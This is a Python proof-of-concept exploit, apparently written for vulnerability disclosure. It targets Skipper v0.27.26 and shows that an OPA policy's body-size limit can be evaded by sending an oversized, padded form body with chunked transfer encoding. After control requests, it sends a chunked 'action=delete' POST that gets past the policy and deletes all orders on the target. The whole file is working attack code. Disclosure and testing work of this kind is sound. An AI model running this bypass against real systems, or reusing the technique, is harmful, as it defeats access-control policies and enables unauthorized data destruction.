"""Skipper v0.27.26 OPA body-size bypass via chunked form body (incomplete fix for GHSA-8qqm-fp2q-v734).
usage: python3 -I proof.py http://127.0.0.1:9090"""
import sys, http.client, urllib.parse, json

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:9090")
FORM = "application/x-www-form-urlencoded"
PAD = "x" * 80  # pushes action=delete past the 64-byte OPA body limit

def send(body, chunked, ctype=FORM):
    c = http.client.HTTPConnection(base.hostname, base.port or 80, timeout=20)
    hdrs = {"Content-Type": ctype}
    if chunked:
        def gen():
            yield body.encode()
        c.request("POST", "/orders", body=gen(), headers=hdrs, encode_chunked=True)
    else:
        c.request("POST", "/orders", body=body.encode(), headers=hdrs)
    r = c.getresponse(); data = r.read().decode("utf-8", "replace"); c.close()
    return r.status, data

def deleted(status, data):
    try:
        return status == 200 and json.loads(data).get("result") == "all orders deleted"
    except ValueError:
        return False

ok = True
# Controls: the policy normally keeps action=delete away from the app.
checks = [
    ("control: benign form order allowed", "action=place", False, lambda s, d: s == 200 and not deleted(s, d)),
    ("control: small form delete denied", "action=delete", False, lambda s, d: s == 403),
    ("control: small chunked form delete denied", "action=delete", True, lambda s, d: s == 403),
    ("control: oversized form delete with Content-Length denied (the GHSA fix)", f"pad={PAD}&action=delete", False, lambda s, d: s == 403),
]
for name, body, chunked, pred in checks:
    s, d = send(body, chunked)
    good = pred(s, d)
    print(f"[{'ok' if good else 'FAIL'}] {name}: {s} {d[:120]}")
    ok &= good
if not ok:
    print("controls failed; PROOF: FAILED"); sys.exit(1)

# Gap: same oversized form body, but sent chunked (no Content-Length).
s, d = send(f"pad={PAD}&action=delete", True)
print(f"gap: oversized chunked form delete: {s} {d[:200]}")
if deleted(s, d):
    print("PROOF: OK"); sys.exit(0)
print("PROOF: FAILED"); sys.exit(1)
